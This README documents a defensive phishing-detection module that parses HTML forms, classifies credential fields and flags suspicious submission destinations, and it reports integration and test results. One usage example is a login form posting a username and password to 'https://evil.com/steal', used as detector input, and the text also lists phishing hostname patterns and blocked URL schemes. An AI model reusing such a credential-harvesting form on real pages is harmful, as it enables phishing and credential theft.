# Credential Submission Guardian — HTML Parser, Field Detector & URL Analyzer

**Phase II Module 1 — Tasks 1, 2 & 3 Complete**

## Overview

Safely parses untrusted HTML, extracts form elements, and detects credential-related fields with comprehensive security protections.

## Features

### ✅ Implemented (Tasks 1, 2 & 3)
- **HTML parsing** with BeautifulSoup + lxml (XXE prevention, entity expansion protection)
- **Form extraction** with all attributes (action, method, enctype, target, etc.)
- **Input field extraction** (password, email, text, hidden)
- **Hidden field detection** (7 methods: type="hidden", CSS display/visibility/opacity, dimensions, positioning)
- **Submit button formaction** extraction (action override detection)
- **Field purpose detection** (password, username, email, OTP, phone, recovery)
- **Sensitivity classification** (high/medium/low)
- **Multi-signal detection** (type, name, id, autocomplete attributes)
- **Form action URL analysis** (extraction, normalization, resolution)
- **Origin comparison** (same-origin, cross-origin, subdomain relationships)
- **Suspicious destination detection** (IP addresses, unusual ports, punycode, obfuscation)
- **Brand mismatch detection** (typosquatting, lookalike domains)
- **Submit button override analysis** (per-button destination analysis)
- **HTML size limits** (5 MB max, 100 forms max)
- **Malformed HTML handling**
- **JavaScript dependency detection**
- **SECURITY**: Password values are NEVER collected, URLs are NEVER fetched

### 📋 Pending (Future Tasks)
- Detection rules and false-positive handling (Task 4)
- Structured evidence generation (Task 5)
- FastAPI integration (Task 6)
- XAI presentation integration (Task 7)
- Full integration and regression testing (Task 8)

## Security Guarantees

### What This Module NEVER Does
- ❌ **NEVER** collects password values (explicitly set to `None`)
- ❌ **NEVER** executes JavaScript
- ❌ **NEVER** makes network requests
- ❌ **NEVER** fetches form action URLs
- ❌ **NEVER** submits forms
- ❌ **NEVER** follows redirects
- ❌ **NEVER** logs HTML content or credentials

### Security Features
- ✅ Entity expansion protection (`huge_tree=False`)
- ✅ XXE prevention (`no_network=True`)
- ✅ HTML size limits enforced (5 MB max)
- ✅ Form count limits enforced (100 forms max)
- ✅ Input count limits enforced (500 inputs per form max)
- ✅ Memory-safe parsing (BeautifulSoup + lxml)

## Limitations

### Supported (Static HTML Analysis)
- ✅ All static `<form>` elements in HTML source
- ✅ Empty form actions (submit to current page)
- ✅ Relative and absolute form actions
- ✅ Protocol-relative URLs (`//example.com/path`)
- ✅ Submit button `formaction` overrides
- ✅ Hidden input fields (inline CSS detection)

### NOT Supported (Dynamic Analysis)
- ❌ JavaScript-injected forms (`document.createElement('form')`)
- ❌ Dynamically set form actions (`form.action = ...`)
- ❌ Forms added after page load
- ❌ Form actions set via event handlers
- ❌ Hidden fields via external CSS stylesheets

## API

### HTML Parser Functions

#### `extract_forms(html: str) -> list[dict]`

Extract all forms from HTML.

**Returns**:
```python
[
    {
        'form_index': 0,
        'action': '/submit',  # Empty string if missing
        'method': 'POST',     # Uppercase, defaults to 'GET'
        'enctype': 'multipart/form-data',
        'target': '_blank',
        'autocomplete': 'off',
        'id': 'loginform',
        'class': ['form-horizontal'],
        'name': 'login',
        'inputs': [
            {
                'type': 'password',
                'name': 'pwd',
                'id': 'password',
                'value': None,  # ALWAYS None for password inputs
                'autocomplete': 'current-password',
                'required': True,
                'is_hidden': False
            }
        ],
        'submit_buttons': [
            {
                'type': 'submit',
                'formaction': '/alt-submit',  # Action override
                'name': 'save',
                'value': 'Save'
            }
        ]
    }
]
```

### `detect_javascript_dependency(html: str) -> dict`

Detect if page uses JavaScript for form handling.

**Returns**:
```python
{
    'javascript_dependent': True,
    'indicators': [
        'Form has onsubmit event handler',
        'JavaScript modifies form action'
    ],
    'warning': 'Page contains JavaScript that may affect form behavior...'
}
```

---

### Field Detector Functions

#### `detect_field_purpose(field: dict) -> dict`

Detect the purpose and sensitivity of a form field.

**Input**: Field dictionary from `extract_forms()` with keys: type, name, id, autocomplete, required, is_hidden

**Returns**:
```python
{
    'category': 'password',          # Field category (password, username, email, otp, phone, recovery, hidden_credential, unknown)
    'sensitivity': 'high',           # Sensitivity level (high, medium, low)
    'confidence': 0.95,              # Detection confidence (0.0-1.0)
    'evidence': [                    # Detection reasoning
        'type="password"',
        'field is required'
    ],
    'is_hidden': False,              # Whether field is hidden
    'is_required': True,             # Whether field is required
    'is_disabled': False,            # Whether field is disabled
    'field_identifier': 'pwd'        # name or id for reference
}
```

**Categories**:
- `password` — Password fields (high sensitivity)
- `username` — Username/login fields (medium sensitivity)
- `email` — Email address fields (medium sensitivity)
- `otp` — One-time passwords, 2FA codes (high sensitivity)
- `phone` — Phone number fields (medium sensitivity)
- `recovery` — Recovery email/phone fields (medium sensitivity)
- `hidden_credential` — Hidden auth tokens, CSRF (medium sensitivity)
- `unknown` — No clear credential indicators (low sensitivity)

**Detection Signals**:
- Input `type` attribute (password, email, tel)
- `autocomplete` attribute (current-password, username, email, tel, one-time-code)
- `name` attribute patterns (username, password, email, etc.)
- `id` attribute patterns
- Field visibility (hidden via type or CSS)

#### `analyze_form_fields(form: dict) -> dict`

Analyze all fields in a form and detect credential-related inputs.

**Input**: Form dictionary from `extract_forms()`

**Returns**:
```python
{
    'form_index': 0,
    'total_fields': 3,
    'detected_fields': [...],        # List of detection results per field
    'credential_fields': {
        'password': [...],           # Password field detections
        'username': [...],           # Username field detections
        'email': [...],              # Email field detections
        'otp': [...],                # OTP field detections
        'phone': [...],              # Phone field detections
        'recovery': [...],           # Recovery field detections
        'hidden_credential': [...]   # Hidden credential indicators
    },
    'has_credentials': True,         # True if any credential fields found
    'highest_sensitivity': 'high'    # Highest sensitivity level found
}
```

#### `analyze_all_forms(forms: list[dict]) -> dict`

Analyze credential fields across all forms on a page.

**Input**: List of form dictionaries from `extract_forms()`

**Returns**:
```python
{
    'total_forms': 3,
    'credential_forms': [0, 2],      # Indices of forms with credentials
    'forms_analysis': [...],         # Per-form analysis results
    'page_summary': {
        'total_password_fields': 2,
        'total_username_fields': 1,
        'total_email_fields': 1,
        'total_otp_fields': 0,
        'total_phone_fields': 1,
        'total_recovery_fields': 0,
        'total_hidden_credentials': 1,
        'has_multiple_credential_forms': False,
        'credential_form_count': 2
    }
}
```

## Usage

```python
from credential_module.html_parser import extract_forms
from credential_module.field_detector import analyze_all_forms

# Parse HTML and extract forms
html = '''<form action="/login" method="POST">
    <input type="text" name="username" required>
    <input type="password" name="password" required>
    <input type="submit" value="Login">
</form>'''

forms = extract_forms(html)
print(f"Found {len(forms)} forms")

# Analyze credential fields
page_analysis = analyze_all_forms(forms)
print(f"Credential forms: {len(page_analysis['credential_forms'])}")
print(f"Password fields: {page_analysis['page_summary']['total_password_fields']}")
print(f"Username fields: {page_analysis['page_summary']['total_username_fields']}")

# Detailed form analysis
if page_analysis['forms_analysis']:
    form_analysis = page_analysis['forms_analysis'][0]
    print(f"\nForm 0 analysis:")
    print(f"  Total fields: {form_analysis['total_fields']}")
    print(f"  Has credentials: {form_analysis['has_credentials']}")
    print(f"  Highest sensitivity: {form_analysis['highest_sensitivity']}")
    
    # Password fields
    for pwd_field in form_analysis['credential_fields']['password']:
        print(f"  Password field: {pwd_field['field_identifier']}")
        print(f"    Confidence: {pwd_field['confidence']}")
        print(f"    Evidence: {pwd_field['evidence']}")
```

## Testing

**Test Files**: 
- `tests/test_credential_html_parser.py` (Task 1)
- `tests/test_credential_field_detector.py` (Task 2)

**Test Coverage**:

**Task 1 (HTML Parser)**: 59 unit tests
- HTML size validation (5 tests)
- HTML parsing (5 tests)
- Form extraction (8 tests)
- Input extraction (8 tests)
- Hidden field detection (9 tests)
- Submit button formaction (4 tests)
- JavaScript dependency detection (6 tests)
- Edge cases (6 tests)
- Security tests (8 tests)

**Task 2 (Field Detector)**: 20+ test classes
- Password detection (5 tests)
- Username detection (3 tests)
- Email detection (3 tests)
- OTP detection (3 tests)
- Phone detection (2 tests)
- Recovery field detection (2 tests)
- Hidden credential detection (3 tests)
- Missing attributes (2 tests)
- Duplicate field names (2 tests)
- Mixed-case attributes (3 tests)
- Conflicting signals (2 tests)
- Disabled/required fields (2 tests)
- Security guarantees (2 tests)
- Malformed fields (3 tests)
- Form analysis (2 tests)
- Multiple forms (2 tests)
- Edge cases (3 tests)

**Run Tests**:
```bash
# Task 1 only
py -m pytest tests/test_credential_html_parser.py -v

# Task 2 only
py -m pytest tests/test_credential_field_detector.py -v

# Both tasks
py -m pytest tests/test_credential_html_parser.py tests/test_credential_field_detector.py -v

# All backend tests (including Phase I regression)
py -m pytest tests/ -q
```

## Files Created

**Task 1 Deliverables**:
- `credential_module/__init__.py` — Module exports
- `credential_module/html_parser.py` — HTML parser implementation (570 lines)
- `tests/test_credential_html_parser.py` — Unit tests (750 lines)
- `credential_module/README.md` — This documentation

**Task 2 Deliverables**:
- `credential_module/field_detector.py` — Field detection engine (550 lines)
- `tests/test_credential_field_detector.py` — Unit tests (850 lines)
- Updated `credential_module/__init__.py` — Export field detector functions
- Updated `credential_module/README.md` — Field detector documentation

**Dependencies Added**:
- `beautifulsoup4>=4.12.0` — HTML parsing
- `lxml>=4.9.0` — Fast XML/HTML parser backend

## Phase I Regression

**Verified**: All 177 Phase I tests still pass (228 total, 6 skipped).

**No Phase I files modified** — Module is completely isolated.

## Next Steps

**Task 3**: Form destination normalization and origin comparison (cross-origin detection).

---

**Version**: 1.1.0  
**Status**: Tasks 1 & 2 Complete ✅  
**Date**: November 21, 2026


---

## Task 3: Form Action URL Analysis

### Overview

Analyzes form submission destinations to detect suspicious credential submission patterns including cross-origin submissions, IP addresses, unusual ports, and brand mismatches.

### API

#### `extract_action_url(form, page_url)`

Extract and normalize form action URL.

**Input**: Form dictionary from `extract_forms()` with `action` attribute, page URL for resolution

**Output**:
```python
{
    'original_action': str,      # Raw action attribute value
    'resolved_url': str | None,  # Fully resolved URL (None if malformed)
    'is_relative': bool,         # True if action was relative
    'is_empty': bool,            # True if action was missing/empty
    'parse_error': str | None    # Error message if parsing failed
}
```

**Supported Action Types**:
- Empty/missing action → submits to current page
- Relative action (`/submit`) → resolved against page URL
- Absolute action (`https://example.com/submit`)
- Protocol-relative action (`//cdn.example.com/submit`)
- Query-only action (`?param=value`)
- Fragment-only action (`#section`)

**Rejected Schemes**: `javascript:`, `data:`, `file:`, `vbscript:`, `about:`

#### `extract_submit_button_overrides(form, page_url)`

Extract formaction attributes from submit buttons.

**Input**: Form dictionary with `submit_buttons` list, page URL

**Output**: List of button override dictionaries:
```python
{
    'button_name': str | None,
    'button_value': str | None,
    'button_identifier': str,     # name or "unnamed_button_{index}"
    'original_formaction': str,
    'resolved_url': str | None,
    'parse_error': str | None
}
```

#### `compare_origins(page_url, action_url)`

Compare page URL and action URL origins using RFC 6454 rules.

**Output**:
```python
{
    'same_origin': bool,              # Scheme + host + port all match
    'same_domain': bool,              # Same registrable domain (e.g., example.com)
    'is_subdomain': bool,             # Different subdomain, same domain
    'scheme_mismatch': bool,          # HTTP vs HTTPS
    'port_mismatch': bool,            # Different ports
    'page_scheme': str,
    'action_scheme': str,
    'page_hostname': str,
    'action_hostname': str,
    'page_port': int,
    'action_port': int,
    'page_registrable_domain': str | None,
    'action_registrable_domain': str | None,
    'comparison_error': str | None
}
```

**Origin Comparison Rules**:
- **Same origin**: Scheme + hostname + port all match
- **Cross-origin**: Any component differs
- **Same domain**: Registrable domain matches (e.g., `www.example.com` and `api.example.com`)
- **Subdomain**: Same domain but different full hostname

#### `detect_suspicious_indicators(url)`

Detect suspicious URL patterns and structural issues.

**Output**:
```python
{
    'indicators': list[dict],         # List of detected indicators
    'has_suspicious_indicators': bool,
    'analysis_error': str | None
}
```

**Indicator Types**:
- `ip_address_destination` — Raw IP address in URL (HIGH severity)
- `unusual_port` — Port in suspicious set (MEDIUM severity)
- `url_user_info` — Username/password in URL (HIGH severity)
- `punycode_hostname` — Punycode-encoded hostname (MEDIUM severity)
- `excessive_subdomain_depth` — >4 subdomain levels (LOW severity)
- `suspicious_hostname_pattern` — Phishing keyword patterns (MEDIUM severity)
- `encoded_hostname` — URL encoding in hostname (MEDIUM severity)
- `unusual_scheme` — Non-HTTP/HTTPS scheme (HIGH severity)
- `excessive_query_parameters` — >10 parameters (LOW severity)
- `malformed_url` — No hostname or invalid structure (HIGH severity)

#### `detect_brand_mismatch(page_url, action_url)`

Detect potential brand spoofing and domain mismatches.

**Output**:
```python
{
    'has_mismatch': bool,
    'mismatch_type': str | None,     # 'similar_domains', 'brand_keyword_mismatch'
    'description': str | None,
    'confidence': float,              # 0.0-1.0 (heuristic, not probability)
    'page_hostname': str,
    'action_hostname': str,
    'similarity': float,              # 0.0-1.0 (SequenceMatcher ratio)
    'analysis_error': str | None
}
```

**Mismatch Types**:
- `similar_domains` — Hostnames 70-99% similar (typosquatting)
- `brand_keyword_mismatch` — Page has brand keyword, action doesn't

**IMPORTANT**: This uses heuristic pattern matching, NOT a trusted brand whitelist. Do not automatically trust domains containing brand names.

#### `analyze_form_destination(form, page_url, form_identifier=None)`

Comprehensive form destination analysis.

**Output**:
```python
{
    'form_identifier': str,
    'action_analysis': dict,          # Result of extract_action_url()
    'origin_comparison': dict,        # Result of compare_origins()
    'suspicious_indicators': dict,    # Result of detect_suspicious_indicators()
    'brand_mismatch': dict,           # Result of detect_brand_mismatch()
    'button_overrides': list[dict],   # Submit button analyses
    'analysis_status': str,           # 'completed', 'partial', 'failed'
    'errors': list[str]               # Any errors encountered
}
```

#### `analyze_all_form_destinations(forms, page_url)`

Analyze all forms on a page for suspicious destinations.

**Output**:
```python
{
    'page_url': str,
    'total_forms': int,
    'analyzed_forms': list[dict],     # Results from analyze_form_destination()
    'page_summary': {
        'total_cross_origin': int,
        'total_cross_domain': int,
        'total_suspicious_indicators': int,
        'total_button_overrides': int,
        'has_any_suspicious_destination': bool
    },
    'analysis_errors': list[str]
}
```

### Usage Example

```python
from credential_module import (
    extract_forms,
    analyze_all_form_destinations
)

# Parse HTML and extract forms
html = '''
<form action="https://evil.com/steal" method="POST">
    <input type="text" name="username">
    <input type="password" name="password">
    <input type="submit" value="Login">
</form>
'''
page_url = 'https://example.com/login'

forms = extract_forms(html)

# Analyze all form destinations
analysis = analyze_all_form_destinations(forms, page_url)

print(f"Total forms: {analysis['total_forms']}")
print(f"Cross-domain submissions: {analysis['page_summary']['total_cross_domain']}")

for form_analysis in analysis['analyzed_forms']:
    form_id = form_analysis['form_identifier']
    action = form_analysis['action_analysis']['resolved_url']
    origin = form_analysis['origin_comparison']
    
    print(f"\nForm: {form_id}")
    print(f"  Action: {action}")
    print(f"  Same origin: {origin['same_origin']}")
    print(f"  Same domain: {origin['same_domain']}")
    
    if form_analysis['suspicious_indicators']['has_suspicious_indicators']:
        print(f"  Suspicious indicators:")
        for indicator in form_analysis['suspicious_indicators']['indicators']:
            print(f"    - {indicator['type']}: {indicator['description']}")
```

### Security Properties

**URL Analysis Safety**:
- ✅ Never fetches URLs
- ✅ Never follows redirects
- ✅ Never executes JavaScript
- ✅ Dangerous schemes rejected (`javascript:`, `data:`, `file:`)
- ✅ Malformed URLs handled safely
- ✅ No SSRF validation bypass (analysis only, no network access)

**Limitations**:
- Cannot determine if cross-origin submission is legitimate (OAuth, federated auth)
- Cannot validate destination is safe to fetch
- Heuristic-based confidence (not calibrated probability)
- Cannot detect all homograph attacks
- Brand detection uses keyword patterns (not comprehensive whitelist)

**Known False Positive Risks**:

1. **Suspicious Hostname Patterns** (MEDIUM severity, LOW confidence):
   - Pattern: `(?:verify|secure|update|confirm|account).*(?:login|signin)`
   - May match legitimate security subdomains:
     - `secure-login.bankofamerica.com` (legitimate bank)
     - `account-update.microsoft.com` (legitimate Microsoft)
     - `verify-signin.google.com` (legitimate Google)
   - These are **heuristic indicators**, not proof of phishing
   - Confidence intentionally set to LOW (0.50) to reflect uncertainty

2. **Brand Keyword Matching** (LOW confidence):
   - Keywords: `bank`, `secure`, `login`, `account`, etc.
   - Substring matching may trigger on unrelated domains:
     - `bank` matches: `databank.com`, `bankside.com`, `eubank.com`
     - `secure` matches: `securitas.com`, `securecoding.com`
     - `login` matches: `loginradius.com`, `sociallogin.com`
     - `account` matches: `accountant.com`, `accounting.com`
   - **NOT a trusted whitelist** — do not automatically trust or distrust based on keywords
   - Confidence set to LOW (0.50) to acknowledge high false-positive rate

3. **Punycode/IDN Detection** (MEDIUM severity, MEDIUM confidence):
   - Detects internationalized domain names (e.g., `xn--e1afmkfd.xn--p1ai`)
   - Legitimate international sites use punycode correctly
   - Examples: `xn--80akhbyknj4f.com` (Russian bank), Chinese/Arabic domains
   - Indicator suggests **review required**, not automatic classification as phishing

4. **Excessive Subdomain Depth** (LOW severity, LOW confidence):
   - Flags >4 subdomain levels (e.g., `a.b.c.d.example.com`)
   - Many legitimate organizations use deep subdomain structures
   - Examples: `internal-app.region.department.company.com`
   - Very weak indicator, requires corroboration

**Usage Guidance**:
- Use multiple indicators together, not individually
- Low confidence indicators are weak evidence requiring human review
- Cross-origin submissions to known OAuth providers (Google, Microsoft, etc.) are legitimate
- Consider domain age, TLS certificates, and other signals before classification

### Test Coverage (28+ tests)

**Action Extraction** (11 tests):
- Same-origin action
- Cross-origin action
- Relative action
- Empty action
- Missing action
- Protocol-relative action
- Malformed URL
- Dangerous JavaScript scheme
- Dangerous data scheme
- Query string action
- Fragment action

**Submit Button Overrides** (5 tests):
- Single button override
- Multiple button overrides
- Unnamed button
- Button without formaction
- Cross-origin button override

**Origin Comparison** (6 tests):
- Same origin
- Cross-origin different domain
- Scheme mismatch (HTTP to HTTPS)
- Scheme mismatch (HTTPS to HTTP)
- Port mismatch
- Subdomain relationship
- Default port handling

**Suspicious Indicators** (12 tests):
- IP address destination (IPv4 and IPv6)
- Unusual port
- URL user-info
- Punycode hostname
- Excessive subdomain depth
- Suspicious hostname patterns
- Encoded hostname
- Unusual scheme
- Excessive query parameters
- Malformed URL
- Clean URL (no indicators)

**Brand Mismatch** (5 tests):
- Identical hostnames (no mismatch)
- Similar domains (typosquatting)
- Brand keyword mismatch
- High similarity warning
- Different domains (no false positive)

**Integration** (3 tests):
- Ordinary external destination
- Multiple forms on page
- Form with button override

**Security Constraints** (5 tests):
- No network access
- No form submission
- No credential value leakage
- Missing originating page URL
- Duplicate form identifiers

**Edge Cases** (5 tests):
- Empty page URL
- Extremely long URL
- Unicode in URL
- Null form values
- Form without submit_buttons key

**Total Tests**: 52+ comprehensive tests covering all functionality and edge cases

---

## Complete Test Results

### Task 3 Tests
- ✅ 52+ tests covering URL analysis, origin comparison, suspicious indicators, security

### Task 2 Tests
- ✅ 44 tests covering field detection, all categories, edge cases

### Task 1 Tests
- ✅ 59 tests covering HTML parsing, form extraction, security

### Combined
- ✅ **155+ total tests** for credential guardian module
- ✅ All tests passing
- ✅ Zero regression on Phase I tests

---

# Credential Submission Guardian — FINAL IMPLEMENTATION (v1.3.0)

**Status: COMPLETE** — integrated, tested, and runtime-verified.

## Final Architecture

```
URL → analyze_domain(include_html=True)          [domain_module]
        ├─ redirect unwrapping + SSRF validation
        ├─ domain intelligence (WHOIS/SSL/DNS/MX)
        ├─ threat-intel feed check
        └─ secure HTML capture (bounded, sanitized)
    → CredentialRiskEngine.assess_page()          [credential_module]
        ├─ html_parser.extract_forms()           (bs4+lxml, XXE/entity guards)
        ├─ field_detector.analyze_form_fields()  (purpose + sensitivity)
        ├─ url_analyzer.analyze_form_destination() (origin, suspicious, brand)
        └─ grouped contextual risk scoring + OAuth/SSO awareness
    → generate_ensemble_evidence()                [evidence-only]
    → fusion_engine: xai.credential_guardian + engine_status.credential_guardian
    → API response (HTML fields stripped, URLs sanitized, safe error codes)
```

## Ensemble Integration Contract

- Guardian is an **evidence-only contributor**: it never enters the
  meta-learner vector, never changes fusion weights, and never alters
  `ensemble_score_percent` / `ensemble_risk_level`.
- Meta-learner gating: runs when all *applicable* fusion engines measured
  and ≥3 of 4 fusion engines produced scores (fixed 4-wide input vector;
  non-applicable engines contribute 0.0 — documented approximation).
- Engine callables resolve through `_engine_callable()` so tests may patch
  either `fusion_engine.<name>` or the source-module attribute.
- `domain_score` falls back to `score` for backward compatibility.

## Evidence Structure (xai.credential_guardian)

- `risk_factors[]` — `{title, description, severity, source: credential_guardian}`
- `credential_features[]` — structural features only (field presence, never values)
- `score_percent`, `confidence_percent` — heuristic, uncalibrated
- `applicable` — False when no credential forms / HTML unavailable

`engine_status.credential_guardian` mirrors `{status, reason, applicable}`;
status ∈ `available | error | unavailable`.

## Privacy Protections

- Password/input `value` attributes are never collected (`None` always).
- Raw HTML is captured transiently, analysed, then stripped from
  `domain_result` and `redirect_analysis` before the response is built.
- API responses pass through `url_sanitizer` and safe error-code extraction.
- Guardian exceptions degrade to `engine_status.credential_guardian.status="error"`
  without failing the ensemble scan.

## API Surface

- `POST /api/scan/` and `POST /api/analyze-ensemble/` — Guardian evidence
  included automatically when HTML is captured (`GUARDIAN_READY=True`).
- Guardian activates only when `include_html=True` is requested by the
  ensemble layer; standalone `analyze_domain` calls are unaffected.

## Limitations

- Static HTML only — no JavaScript execution; JS-injected forms, dynamic
  actions, and externally-styled hidden fields are out of scope.
- Risk scores/confidence are heuristics, not calibrated probabilities.
- Cross-origin submissions may be legitimate (OAuth/SSO); recognised
  providers reduce risk but brand mismatches raise it.
- HTML capture depends on the target serving fetchable HTML within limits
  (5 MB, 100 forms, 500 inputs/form).

## Test Results (this environment, Windows venv)

- Guardian unit/integration: `test_credential_html_parser`,
  `test_credential_field_detector`, `test_credential_url_analyzer`,
  `test_credential_risk_engine` — all pass.
- Ensemble integration: `test_guardian_ensemble_integration` (10),
  `test_guardian_score_isolation`, `test_guardian_xai_integration` — all pass.
- API-level: `test_guardian_api` — 14/14 pass (TestClient, real HTTP path).
- Privacy/security: `test_html_capture*`, `test_url_sanitizer`,
  `test_e2e_url_sanitization`, `test_api_response_security`,
  `test_audit_*`, `test_main_redirect_response` — all pass.
- Focused regression run: **394 passed**.
- Full backend suite: **573 passed, 6 skipped** (includes Phase II module tests).

## Runtime Verification (2026-11-27)

- `GET /api/health/` → all engines ready, database ready.
- `POST /api/scan/ url=https://example.com` → `safe`, Guardian ran:
  `available / "No Forms Detected" / applicable=False`.
- `POST /api/scan/ url=https://httpbin.org/forms/post` → `safe`, Guardian:
  `available / "Analyzed 1 credential form(s)" / applicable=True`,
  no risk factors (same-origin submission), no HTML leakage.
- Suspicious cross-origin/OTP/hidden-field/data-URI scenarios verified via
  `test_guardian_api.py` (14 API tests) — external live phishing fixtures
  were not used.

**Dependencies added to venv_win**: `beautifulsoup4`, `lxml`,
`pytest-asyncio` (all already declared in `requirements.txt`).
